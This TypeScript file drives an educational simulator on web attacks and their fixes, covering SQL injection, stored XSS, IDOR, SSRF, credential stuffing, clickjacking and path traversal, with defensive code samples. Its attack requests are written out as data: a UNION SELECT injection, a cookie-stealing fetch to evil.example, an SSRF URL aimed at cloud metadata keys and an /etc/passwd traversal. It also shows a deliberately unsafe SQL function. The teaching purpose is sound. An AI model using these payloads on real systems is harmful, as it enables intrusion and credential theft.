import type { Trace } from '@structura/shared'
import { defaultTrace, type Simulator } from './simulator'
import type { StaticTopic } from './types'

// Written for Structura. Defences follow the OWASP Cheat Sheet Series (SQL Injection Prevention,
// XSS Prevention, SSRF Prevention, Authorization, Credential Stuffing Prevention, Clickjacking
// Defense) and the OWASP Top 10:2025 categories. The credential-stuffing numbers are a worked
// example, not measured rates.

type Attack = 'sqli' | 'xss' | 'idor' | 'ssrf' | 'stuffing' | 'clickjacking' | 'traversal'

const ATTACKS: Record<string, Attack> = {
  'SQL injection in the search box': 'sqli',
  'Stored XSS in a product review': 'xss',
  'IDOR: change the order id in the URL': 'idor',
  'SSRF: a webhook URL pointing at cloud metadata': 'ssrf',
  'Credential stuffing on the login form': 'stuffing',
  'Clickjacking: your page in a hidden frame': 'clickjacking',
  'Path traversal: ../../ in a file name': 'traversal',
}
const CODE = ['The code has the common mistake', 'The code has the fix for this attack']
const WAFS = ['WAF at the edge: off', 'WAF at the edge: on']

// Worked example for credential stuffing.
const LEAKED_PAIRS = 10_000 // email + password pairs from another site's breach
const STILL_WORK = 1 / 200 // an example: people who reuse the same password here
const BOTNET_IPS = 500
const EDGE_LIMIT_PER_MIN = 20 // login attempts per IP address per minute

export function stuffing() {
  const perIp = LEAKED_PAIRS / BOTNET_IPS
  const correct = LEAKED_PAIRS * STILL_WORK
  return { perIp, correct, underLimit: perIp <= EDGE_LIMIT_PER_MIN }
}

/** What a WAF's common rules spot in the request itself. */
const WAF_CATCHES: Record<Attack, boolean> = {
  sqli: true, // "' OR '1'='1" and UNION SELECT match injection rules
  xss: true, // <script>, onerror= match XSS rules
  traversal: true, // ../ sequences match traversal rules
  idor: false, // a normal-looking GET with another number
  ssrf: false, // the dangerous request is the one your server makes, not the one it receives
  stuffing: false, // each IP stays under the per-IP limit
  clickjacking: false, // the attack happens in the victim's browser, on another site
}

export function outcome(attack: Attack, fixed: boolean, waf: boolean): 'waf' | 'code' | 'none' {
  if (waf && WAF_CATCHES[attack]) return 'waf'
  return fixed ? 'code' : 'none'
}

interface Spec {
  from: 'Attacker' | 'Victim Browser'
  intro: string
  request: string
  app: string[]
  vulnerable: { text: string; data: string; nodes: string[] }
  defended: { text: string; data: string; nodes: string[] }
}

function spec(attack: Attack): Spec {
  const s = stuffing()
  switch (attack) {
    case 'sqli':
      return {
        from: 'Attacker',
        intro: 'The attacker types a quote and a bit of SQL into the product search box, hoping the app glues it into its query.',
        request: "GET /search?q=x' UNION SELECT id, email, password_hash FROM users --",
        app: ['Web App', 'Input Validation'],
        vulnerable: {
          text: 'The app builds its SQL by pasting the text in. The quote closes the string, UNION adds a second query, and -- comments out the rest. The search page now lists every user\'s email and password hash.',
          data: "SELECT id, name, price FROM products WHERE name = 'x' UNION SELECT id, email, password_hash FROM users --'\n\n→ 1 | asha@shop.example | $2b$12$9fK…\n→ 2 | ravi@shop.example | $2b$12$Q1x…   (every user)",
          nodes: ['Database'],
        },
        defended: {
          text: 'The query has a placeholder, and the input travels separately as a value. The database looks for a product literally named "x\' UNION SELECT …" and finds none.',
          data: "SELECT id, name, price FROM products WHERE name = $1\nparams: [\"x' UNION SELECT id, email, password_hash FROM users --\"]\n\n→ 0 rows",
          nodes: ['Parameterised Query', 'Database'],
        },
      }
    case 'xss':
      return {
        from: 'Attacker',
        intro: 'The attacker posts a product review that contains HTML with a script hidden in an image error handler.',
        request: 'POST /products/7/reviews\n{"text": "Great! <img src=x onerror=\\"fetch(\'https://evil.example/c?\'+document.cookie)\\">"}',
        app: ['Web App', 'Database'],
        vulnerable: {
          text: 'The review is saved as it is and later put into the page as raw HTML. Every visitor\'s browser runs the script, which sends their cookies to the attacker. That is stored XSS (cross-site scripting).',
          data: 'page HTML: <p>Great! <img src=x onerror="fetch(\'https://evil.example/c?\'+document.cookie)"></p>\n\nvisitor\'s browser → GET https://evil.example/c?session=s_9f2c…',
          nodes: ['Victim Browser', 'Attacker'],
        },
        defended: {
          text: 'The page encodes the review as text, so < becomes &lt; and nothing runs. The Content-Security-Policy header also forbids inline scripts, and the session cookie is HttpOnly, so scripts can\'t read it anyway.',
          data: 'page HTML: <p>Great! &lt;img src=x onerror=…&gt;</p>   (shown as text)\nContent-Security-Policy: script-src \'self\'\nSet-Cookie: session=…; HttpOnly; Secure; SameSite=Lax',
          nodes: ['Output Encoding + CSP', 'Victim Browser'],
        },
      }
    case 'idor':
      return {
        from: 'Attacker',
        intro: 'The attacker is a real, signed-in customer (user 38). Their own order is /api/orders/1001. They change the number to 1002.',
        request: 'GET /api/orders/1002\nCookie: session=s_38…   (a valid session, for user 38)',
        app: ['Web App', 'Input Validation'],
        vulnerable: {
          text: 'The app checks that someone is signed in, but not who owns order 1002. It returns another customer\'s name, address and items. A script can walk every number from 1 to 1 million. This is an IDOR (insecure direct object reference).',
          data: 'SELECT * FROM orders WHERE id = 1002\n\n→ 200 OK {"id": 1002, "customer": "Ravi", "address": "14 MG Road, Pune", …}',
          nodes: ['Database'],
        },
        defended: {
          text: 'The query includes the owner, taken from the session, not from the URL. Order 1002 isn\'t user 38\'s, so no row comes back and the app answers 404, without even confirming the order exists.',
          data: 'SELECT * FROM orders WHERE id = $1 AND customer_id = $2\nparams: [1002, 38]  (38 comes from the session)\n\n→ 0 rows → 404 Not Found',
          nodes: ['Access Check', 'Parameterised Query', 'Database'],
        },
      }
    case 'ssrf':
      return {
        from: 'Attacker',
        intro: 'The app lets customers register a webhook URL and calls it when an order ships. The attacker registers the cloud\'s internal metadata address.',
        request: 'POST /api/webhooks\n{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role"}',
        app: ['Web App', 'URL Fetcher'],
        vulnerable: {
          text: 'The server fetches the URL from inside your network, where 169.254.169.254 answers. It returns the server\'s temporary cloud keys, and the app shows the reply in the "test webhook" screen. That is SSRF (server-side request forgery).',
          data: 'URL Fetcher → GET http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role\n\n→ {"AccessKeyId": "ASIA…", "SecretAccessKey": "…", "Token": "…"}',
          nodes: ['URL Fetcher', 'Cloud Metadata Service'],
        },
        defended: {
          text: 'The fetcher allows only https, looks up the name first and refuses private and link-local addresses (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16, 127.0.0.0/8, 169.254.0.0/16), follows no redirects, and the instance requires IMDSv2 tokens.',
          data: 'resolve 169.254.169.254 → link-local range 169.254.0.0/16 → refused\n\n→ 400 Bad Request {"error": "webhook URL must be a public https address"}',
          nodes: ['URL Fetcher', 'Security Logs'],
        },
      }
    case 'stuffing':
      return {
        from: 'Attacker',
        intro: `The attacker has ${LEAKED_PAIRS / 1000}k email and password pairs leaked from another website. A botnet of ${BOTNET_IPS} machines tries each pair once on your login form.`,
        request: `POST /login  ×${LEAKED_PAIRS / 1000}k, from ${BOTNET_IPS} IP addresses\n${LEAKED_PAIRS / 1000}k ÷ ${BOTNET_IPS} = ${s.perIp} attempts per address`,
        app: ['Web App', 'Rate Limiter'],
        vulnerable: {
          text: `Each account gets only one try, so a "5 failures and lock" rule never fires, and each address stays at ${s.perIp} attempts, so a per-address limit never fires either. If 1 in 200 people reused their password here (an example rate), ${s.correct} accounts are taken over.`,
          data: `${LEAKED_PAIRS / 1000}k × 1/200 = ${s.correct} correct passwords\nper account: 1 attempt   (lockout after 5: never triggers)\nper address: ${s.perIp} attempts   (limit ${EDGE_LIMIT_PER_MIN}/min: never triggers)\n→ ${s.correct} accounts taken over`,
          nodes: ['Database'],
        },
        defended: {
          text: `The ${s.correct} correct passwords still need a second factor, so none get in. A bot check on the form slows the botnet, the spike of ${LEAKED_PAIRS / 1000}k failures raises an alert, and new passwords are checked against breach lists.`,
          data: `${s.correct} correct passwords → MFA code required → 0 takeovers\nalert: login failures 10k in 30 min (normal: about 200)\nsign-up: password found in breach list → rejected`,
          nodes: ['Rate Limiter', 'Security Logs'],
        },
      }
    case 'clickjacking':
      return {
        from: 'Victim Browser',
        intro: 'The victim opens the attacker\'s "win a prize" page. It loads your site\'s Delete account page in an invisible frame, right under a big "Claim prize" button.',
        request: '<iframe src="https://shop.example/account/delete" style="opacity:0; position:absolute; top:240px"></iframe>\n<button>Claim prize</button>',
        app: ['Web App'],
        vulnerable: {
          text: 'Your page allows itself to be framed. The victim is signed in, so their cookie goes with the frame\'s request. They click "Claim prize" and actually click your real "Delete my account" button.',
          data: 'response headers: (no frame-ancestors, no X-Frame-Options)\nvictim clicks → POST /account/delete with the victim\'s cookie → account deleted',
          nodes: ['Victim Browser', 'Database'],
        },
        defended: {
          text: 'Your pages send a header that forbids other sites from framing them. The browser refuses to show your page inside the attacker\'s frame, so there is nothing to click.',
          data: "Content-Security-Policy: frame-ancestors 'none'\nX-Frame-Options: DENY   (for old browsers)\n\nbrowser: refused to display 'https://shop.example/account/delete' in a frame",
          nodes: ['Output Encoding + CSP', 'Victim Browser'],
        },
      }
    case 'traversal':
      return {
        from: 'Attacker',
        intro: 'The app serves invoices by file name. The attacker puts ../ in the name to climb out of the invoices folder.',
        request: 'GET /invoices/download?file=../../../etc/passwd',
        app: ['Web App', 'Input Validation'],
        vulnerable: {
          text: 'The app joins the folder and the name, and every ../ goes up one folder. It reads a system file instead of an invoice. The same trick reaches .env files with database passwords.',
          data: "path.join('/srv/app/invoices', '../../../etc/passwd') → '/etc/passwd'\n\n→ 200 OK root:x:0:0:root:/root:/bin/bash …",
          nodes: ['File Store'],
        },
        defended: {
          text: 'The app resolves the full path and refuses it unless it is still inside the invoices folder. Better still, it looks the file up by invoice id and owner, so a name from the user never becomes a path.',
          data: "resolve('/srv/app/invoices', '../../../etc/passwd') = '/etc/passwd'\nstarts with '/srv/app/invoices/'? no → 400 Bad Request",
          nodes: ['Input Validation', 'Security Logs'],
        },
      }
  }
}

const simulator: Simulator = {
  fields: [
    { id: 'attack', label: 'Attack', options: Object.keys(ATTACKS) },
    { id: 'code', label: 'Your code', options: CODE },
    { id: 'waf', label: 'Edge', options: WAFS },
  ],
  defaults: { attack: 'SQL injection in the search box', code: CODE[0], waf: WAFS[0] },
  run(values): Trace {
    const attack = ATTACKS[values.attack] ?? 'sqli'
    const fixed = values.code === CODE[1]
    const waf = values.waf === WAFS[1]
    const result = outcome(attack, fixed, waf)
    const s = spec(attack)
    const steps: Trace['steps'] = []

    steps.push({ text: s.intro, nodes: [s.from], data: s.request })

    if (attack === 'clickjacking') {
      steps.push({
        text: 'The edge can\'t help here: the attack page lives on another site, and the framed request from the victim\'s browser looks completely normal.',
        nodes: ['Edge + WAF'],
        data: 'GET /account/delete  (real browser, real cookie)  → pass',
      })
    } else {
      steps.push({
        text: !waf
          ? 'There is no WAF (web application firewall), so the edge passes the request straight to the app.'
          : WAF_CATCHES[attack]
            ? 'The WAF\'s rules match the payload and block it before it reaches your code. That helps, but attackers can disguise payloads (other encodings, spacing), so the code fix is still needed.'
            : attack === 'stuffing'
              ? `The WAF\'s per-address limit is ${EDGE_LIMIT_PER_MIN} logins a minute, but each address only tries ${stuffing().perIp} times in all, so every attempt passes.`
              : attack === 'ssrf'
                ? 'The WAF sees a URL in a JSON body, which is normal for a webhook form. The dangerous request is the one your server will make later, which the WAF never sees.'
                : 'The WAF sees an ordinary, valid request from a signed-in user. Nothing in it looks like an attack: only your code knows order 1002 isn\'t theirs.',
        nodes: ['Edge + WAF'],
        data: !waf ? 'WAF: off → pass' : WAF_CATCHES[attack] ? 'WAF rule matched → 403 Forbidden' : 'WAF: no rule matches → pass',
      })
    }

    if (result !== 'waf') {
      steps.push({
        text: fixed ? 'The request reaches the app, which has the fix for this attack.' : 'The request reaches the app, which has the common mistake.',
        nodes: s.app,
        data: fixed ? 'code path: defended' : 'code path: vulnerable',
      })
      const r = fixed ? s.defended : s.vulnerable
      steps.push({ text: r.text, nodes: r.nodes, data: r.data })
    }

    steps.push({
      text:
        result === 'none'
          ? 'Nothing logged it as an attack. Most breaches like this are found weeks later, from a customer complaint or data for sale. Log failed checks and alert on spikes.'
          : 'The blocked attempt is logged with the address, user and rule, so a spike can raise an alert and someone can look.',
      nodes: ['Security Logs'],
      data:
        result === 'none'
          ? 'security log: (nothing)'
          : `security log: {"event": "${attack}_blocked", "by": "${result === 'waf' ? 'waf' : 'app'}", "ip": "203.0.113.9", "at": "2026-12-24T12:31:05Z"}`,
    })

    const verdict = result === 'waf' ? 'blocked by the WAF' : result === 'code' ? 'stopped by the code fix' : 'attack succeeded'
    return { input: `${values.attack} · ${fixed ? 'fixed code' : 'common mistake'} · ${waf ? 'WAF on' : 'WAF off'} → ${verdict}`, steps }
  },
}

export const webAttacks: StaticTopic = {
  kind: 'static',
  difficulty: 'Intermediate',
  id: 'web-attacks',
  title: 'Web Attacks and How to Stop Them',
  blurb: 'SQL injection, XSS, CSRF, IDOR, SSRF, credential stuffing, clickjacking and path traversal: how each one works and the fix that stops it',
  guides: ['top-12-tips-for-api-security', 'primer-security', 'how-to-store-passwords-in-the-database', 'top-network-security-cheatsheet', 'cybersecurity-101-in-one-picture'],
  takeaways: [
    'Most web attacks are one mistake: the app treats data from the user as code (SQL injection, XSS) or as proof of who may see something (IDOR).',
    'Parameterised queries stop SQL injection completely; escaping by hand and blocking quote characters do not.',
    'Encode output for where it goes (HTML, attribute, URL), add a Content-Security-Policy, and make session cookies HttpOnly so a script can\'t steal them.',
    'Check ownership on every request: put the signed-in user\'s id in the query\'s WHERE clause, never trust an id from the URL alone.',
    'When your server fetches a URL a user gave it, refuse private addresses and redirects, or an attacker can reach your internal network and cloud keys (SSRF).',
    'A WAF helps against obvious payloads but can\'t see broken access control or SSRF; fix the code first and treat the WAF as a second layer.',
  ],
  architecture: {
    replace: false,
    direction: 'right',
    groups: [
      { id: 'app', label: 'Your app' },
      { id: 'private', label: 'Private network' },
    ],
    nodes: [
      { id: 'attacker', label: 'Attacker', shape: 'ellipse', color: 'red', group: null },
      { id: 'victim', label: 'Victim Browser', shape: 'ellipse', color: 'blue', group: null },
      { id: 'edge', label: 'Edge + WAF', shape: 'cloud', color: 'violet', group: null },
      { id: 'web', label: 'Web App', shape: 'rectangle', color: 'violet', group: 'app' },
      { id: 'limit', label: 'Rate Limiter', shape: 'rectangle', color: 'red', group: 'app' },
      { id: 'valid', label: 'Input Validation', shape: 'diamond', color: 'violet', group: 'app' },
      { id: 'access', label: 'Access Check', shape: 'diamond', color: 'violet', group: 'app' },
      { id: 'query', label: 'Parameterised Query', shape: 'rectangle', color: 'violet', group: 'app' },
      { id: 'encode', label: 'Output Encoding + CSP', shape: 'rectangle', color: 'violet', group: 'app' },
      { id: 'fetcher', label: 'URL Fetcher', shape: 'rectangle', color: 'orange', group: 'app' },
      { id: 'logs', label: 'Security Logs', shape: 'rectangle', color: 'orange', group: 'app' },
      { id: 'files', label: 'File Store', shape: 'rectangle', color: 'green', group: 'private' },
      { id: 'db', label: 'Database', shape: 'rectangle', color: 'green', group: 'private' },
      { id: 'meta', label: 'Cloud Metadata Service', shape: 'rectangle', color: 'green', group: 'private' },
    ],
    edges: [
      { from: 'attacker', to: 'edge', label: 'payloads', dashed: false },
      { from: 'attacker', to: 'victim', label: 'evil page or link', dashed: true },
      { from: 'victim', to: 'edge', label: 'HTTPS', dashed: false },
      { from: 'edge', to: 'web', label: 'passed', dashed: false },
      { from: 'web', to: 'limit', label: 'logins', dashed: false },
      { from: 'web', to: 'valid', label: 'input', dashed: false },
      { from: 'valid', to: 'access', label: 'valid', dashed: false },
      { from: 'access', to: 'query', label: 'owner ok', dashed: false },
      { from: 'query', to: 'db', label: 'SQL + params', dashed: false },
      { from: 'valid', to: 'files', label: 'safe path', dashed: false },
      { from: 'web', to: 'encode', label: 'render', dashed: false },
      { from: 'encode', to: 'victim', label: 'safe HTML', dashed: false },
      { from: 'web', to: 'fetcher', label: 'webhook URL', dashed: false },
      { from: 'fetcher', to: 'meta', label: 'must be refused', dashed: true },
      { from: 'web', to: 'logs', label: 'blocked attempts', dashed: true },
    ],
  },
  database: null,
  explanation: {
    title: 'Web Attacks and How to Stop Them',
    summary:
      'Most attacks on web apps come from one mistake: trusting what the user sends. Glue input into SQL and it becomes SQL injection; put it into a page as HTML and it becomes XSS (cross-site scripting); trust an id in the URL and anyone can read anyone\'s orders (IDOR, insecure direct object reference); fetch a URL a user gave you and they can reach your private network (SSRF, server-side request forgery). Each has a precise fix in your code, and a WAF (web application firewall) at the edge is a second layer, not the fix.',
    sections: [
      {
        heading: 'Overview',
        body: 'An attack is input your app didn\'t expect, used to make it do something it shouldn\'t. Injection attacks (SQL injection, XSS, path traversal) smuggle code or commands inside data. Access-control attacks (IDOR, CSRF, cross-site request forgery) make the app act for the wrong person. SSRF turns your server into the attacker\'s browser inside your network. Credential stuffing and brute force guess passwords at scale. Clickjacking tricks a real user into clicking a hidden button. The OWASP Top 10 (the Open Worldwide Application Security Project\'s list of the biggest web risks) groups all of these; in its 2025 edition, broken access control is number 1 and injection is number 5.',
      },
      {
        heading: 'Requirements',
        body: 'What a secure app must do:\n- Keep user input as data: never let it become SQL, HTML, script or a file path.\n- Check who is asking, and whether they may touch this exact record, on every request.\n- Make sure requests that change data come from your own pages (CSRF).\n- Never let user-given URLs reach private addresses.\n- Make password guessing too slow and too noisy to work, and require a second factor for risky accounts.\n- Log blocked attempts and alert on spikes, so an attack is seen while it happens.',
      },
      {
        heading: 'Capacity estimates',
        body: '- An IDOR on numeric order ids: a script at 50 requests a second walks 1 million orders in 1 million ÷ 50 = 20k seconds, about 5.6 hours.\n- Credential stuffing: 10k leaked pairs from a botnet of 500 addresses is 20 attempts per address, under a 20-a-minute limit, so per-address limits alone never trigger.\n- If 1 in 200 of those passwords still work (an example rate), that is 50 accounts; with a second factor, 0.\n- Store passwords with a slow hash such as bcrypt: each step of its cost doubles the work, so cost 12 is 2¹² = 4,096 rounds, twice as slow as cost 11. Guessing against a stolen hash becomes thousands of times slower than with a fast hash.',
      },
      {
        heading: 'Step by step',
        body: '1. A request from the Attacker or a Victim Browser first meets the Edge + WAF, which blocks obvious payloads and floods.\n2. The Web App receives what passes; logins go through the Rate Limiter.\n3. Input Validation checks types, lengths and allowed values, and keeps file names inside their folder before the File Store is read.\n4. The Access Check makes sure the signed-in user may touch this exact record.\n5. The Parameterised Query sends SQL and values separately to the Database.\n6. Output Encoding + CSP turns data into safe HTML and tells the Victim Browser which scripts may run.\n7. The URL Fetcher calls only public https addresses, never the Cloud Metadata Service.\n8. Every blocked attempt goes to Security Logs, which alert on spikes.',
      },
      {
        heading: 'Components',
        body: '- Attacker: anyone sending crafted input, often from many machines.\n- Victim Browser: a real user\'s browser, which an attacker\'s page can make send requests.\n- Edge + WAF: the CDN edge with a web application firewall: rules for known payloads, rate limits, bot checks.\n- Web App: your server code, where the real fixes live.\n- Rate Limiter: counts attempts per account, per address and overall, usually in Redis.\n- Input Validation: checks every input\'s type, size and allowed values, and keeps paths in their folder.\n- Access Check: decides whether this user may read or change this exact record.\n- Parameterised Query: SQL with placeholders; the values travel separately, so input can\'t change the query.\n- Output Encoding + CSP: escapes data for HTML and sends the Content-Security-Policy and framing headers.\n- URL Fetcher: the code that calls webhook and preview URLs, with an allowlist of public addresses.\n- Security Logs: a record of failed logins, blocked rules and denied access, with alerts.\n- File Store: invoices and uploads, outside the folder the web server serves.\n- Database: users, orders and password hashes.\n- Cloud Metadata Service: the cloud\'s internal address (169.254.169.254) that hands a server its temporary keys.',
      },
      {
        heading: 'Key decisions',
        body: '- Parameters everywhere, and an ORM\'s raw-SQL escape hatch only with parameters.\n- A templating framework that escapes by default (React, Thymeleaf), plus a strict CSP; ban innerHTML and dangerouslySetInnerHTML unless the HTML is sanitised.\n- Owner checks in the query (WHERE id = $1 AND customer_id = $2) rather than a check you might forget; random ids (UUIDs) make guessing harder but are not a check.\n- Session cookies HttpOnly, Secure and SameSite=Lax, plus CSRF tokens for changes.\n- A WAF as a second layer, tuned to avoid blocking real users, never instead of code fixes.\n- Multi-factor authentication for accounts worth stealing, and breached-password checks at sign-up.',
      },
      {
        heading: 'Scaling and failure',
        body: '- Attacks are automated: anything that works once works a million times, so measure attempts per account, per address and in total.\n- A WAF has false positives (a real review containing "<script>" as text) and false negatives (encoded payloads); keep its rules in "log" mode first, then block.\n- One forgotten endpoint breaks everything: an admin export without the owner check leaks all data. Test access rules automatically for every route.\n- Errors that show stack traces or SQL help attackers; return a plain message and log the details.\n- Keep dependencies patched: an old library with a known hole is the easiest way in (OWASP 2025 calls this software supply chain failures).',
      },
      {
        heading: 'Interview follow-ups',
        body: '- How do you secure a REST API against SQL injection and XSS?\n- What are the types of XSS, and how does a CSP help?\n- What is the difference between XSS and CSRF?\n- What is an IDOR, and why doesn\'t a UUID fix it?\n- What is SSRF, and why is 169.254.169.254 the famous target?\n- How would you secure a login page?',
      },
    ],
    get trace() {
      return defaultTrace(simulator)
    },
    code: [
      {
        title: 'SQL injection: the mistake and the fix',
        language: 'javascript',
        source: `import pg from 'pg'
const pool = new pg.Pool()

// ❌ The mistake: the input becomes part of the SQL text.
// q = "x' OR '1'='1" turns the WHERE clause into: name = 'x' OR '1'='1'  → every row
export async function searchUnsafe(q) {
  return pool.query(\`SELECT id, name, price FROM products WHERE name = '\${q}'\`)
}

// ✅ The fix: a placeholder. The SQL and the value travel separately,
// so whatever q contains, it can only ever be a value.
export async function search(q) {
  return pool.query('SELECT id, name, price FROM products WHERE name = $1', [q])
}

// Column and table names can't be parameters: pick them from a fixed list.
const SORTABLE = { price: 'price', name: 'name' }
export async function sorted(by) {
  const column = SORTABLE[by] ?? 'name' // never the raw input
  return pool.query(\`SELECT id, name, price FROM products ORDER BY \${column}\`)
}`,
        versions: [
          {
            language: 'java',
            source: `// ❌ Concatenation: the input becomes SQL.
String unsafe = "SELECT id, name, price FROM products WHERE name = '" + q + "'";

// ✅ PreparedStatement: the ? is filled with a value, never parsed as SQL.
try (PreparedStatement ps = connection.prepareStatement(
        "SELECT id, name, price FROM products WHERE name = ?")) {
    ps.setString(1, q);
    try (ResultSet rs = ps.executeQuery()) {
        while (rs.next()) System.out.println(rs.getString("name"));
    }
}

// Spring Data JPA uses parameters for you:
// @Query("SELECT p FROM Product p WHERE p.name = :name")
// List<Product> findByName(@Param("name") String name);`,
          },
        ],
      },
      {
        title: 'IDOR: put the owner in every query',
        language: 'javascript',
        source: `// The user's id comes from the session, which the client can't change.
app.get('/api/orders/:id', requireLogin, async (req, res) => {
  const { rows } = await pool.query(
    'SELECT id, status, total FROM orders WHERE id = $1 AND customer_id = $2',
    [req.params.id, req.user.id],
  )
  // 404, not 403: don't confirm that someone else's order exists.
  if (rows.length === 0) return res.status(404).json({ error: 'Order not found' })
  res.json(rows[0])
})`,
        versions: [
          {
            language: 'java',
            source: `public interface OrderRepository extends JpaRepository<Order, Long> {
    Optional<Order> findByIdAndCustomerId(Long id, Long customerId);
}

@GetMapping("/api/orders/{id}")
OrderView get(@PathVariable Long id, @AuthenticationPrincipal AppUser user) {
    // The owner comes from the authenticated principal, never from the request.
    return orders.findByIdAndCustomerId(id, user.id())
        .map(OrderView::from)
        .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
}`,
          },
        ],
      },
      {
        title: 'SSRF: fetch only public https addresses',
        language: 'javascript',
        source: `import dns from 'node:dns/promises'
import net from 'node:net'

const blocked = new net.BlockList()
for (const [addr, bits] of [['10.0.0.0', 8], ['172.16.0.0', 12], ['192.168.0.0', 16],
  ['127.0.0.0', 8], ['169.254.0.0', 16], ['0.0.0.0', 8], ['100.64.0.0', 10]]) {
  blocked.addSubnet(addr, bits, 'ipv4')
}
blocked.addSubnet('fc00::', 7, 'ipv6') // private IPv6
blocked.addAddress('::1', 'ipv6') // localhost
blocked.addSubnet('fe80::', 10, 'ipv6') // link-local IPv6

export async function safeFetch(raw) {
  const url = new URL(raw)
  if (url.protocol !== 'https:') throw new Error('https only')
  // Check every address the name points to, not just the first one.
  const addrs = await dns.lookup(url.hostname, { all: true })
  for (const { address, family } of addrs) {
    if (blocked.check(address, family === 6 ? 'ipv6' : 'ipv4')) throw new Error('private address')
  }
  // redirect: 'manual' so a public URL can't bounce us to 169.254.169.254.
  // (A name can also change its answer between this check and the fetch; for full safety,
  // connect to the checked address itself, or send these calls through an egress proxy.)
  return fetch(url, { redirect: 'manual', signal: AbortSignal.timeout(5000) })
}`,
        versions: [
          {
            language: 'java',
            source: `public HttpResponse<String> safeFetch(String raw) throws Exception {
    URI uri = URI.create(raw);
    if (!"https".equals(uri.getScheme())) throw new IllegalArgumentException("https only");
    for (InetAddress a : InetAddress.getAllByName(uri.getHost())) {
        if (a.isLoopbackAddress() || a.isLinkLocalAddress() || a.isSiteLocalAddress()
                || a.isAnyLocalAddress() || a.isMulticastAddress()) {
            throw new IllegalArgumentException("private address: " + a.getHostAddress());
        }
    }
    HttpClient client = HttpClient.newBuilder()
        .followRedirects(HttpClient.Redirect.NEVER) // no bouncing to internal addresses
        .connectTimeout(Duration.ofSeconds(5))
        .build();
    return client.send(HttpRequest.newBuilder(uri).GET().build(), HttpResponse.BodyHandlers.ofString());
}`,
          },
        ],
      },
      {
        title: 'Security headers for every page (Express)',
        language: 'javascript',
        source: `app.use((req, res, next) => {
  // XSS: only scripts from our own origin may run; no inline <script> or onerror=.
  // Clickjacking: no other site may put our pages in a frame.
  res.set('Content-Security-Policy', "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'")
  res.set('X-Frame-Options', 'DENY') // the same rule, for old browsers
  res.set('X-Content-Type-Options', 'nosniff') // don't guess that a text file is a script
  res.set('Strict-Transport-Security', 'max-age=31536000; includeSubDomains') // HTTPS only, for 1 year
  res.set('Referrer-Policy', 'strict-origin-when-cross-origin')
  next()
})`,
        versions: [
          {
            language: 'java',
            source: `@Bean
SecurityFilterChain web(HttpSecurity http) throws Exception {
    return http
        .headers(h -> h
            .contentSecurityPolicy(csp -> csp.policyDirectives(
                "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'"))
            .frameOptions(f -> f.deny())
            .httpStrictTransportSecurity(hsts -> hsts.maxAgeInSeconds(31_536_000).includeSubDomains(true)))
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .build();
}`,
          },
        ],
      },
    ],
    related: ['Edge Security: Bot Challenges and CSRF Tokens', 'Authentication', 'Rate Limiter', 'RBAC', 'OSI Model and TCP/IP: One Request Through the Layers'],
  },
  simulator,
}
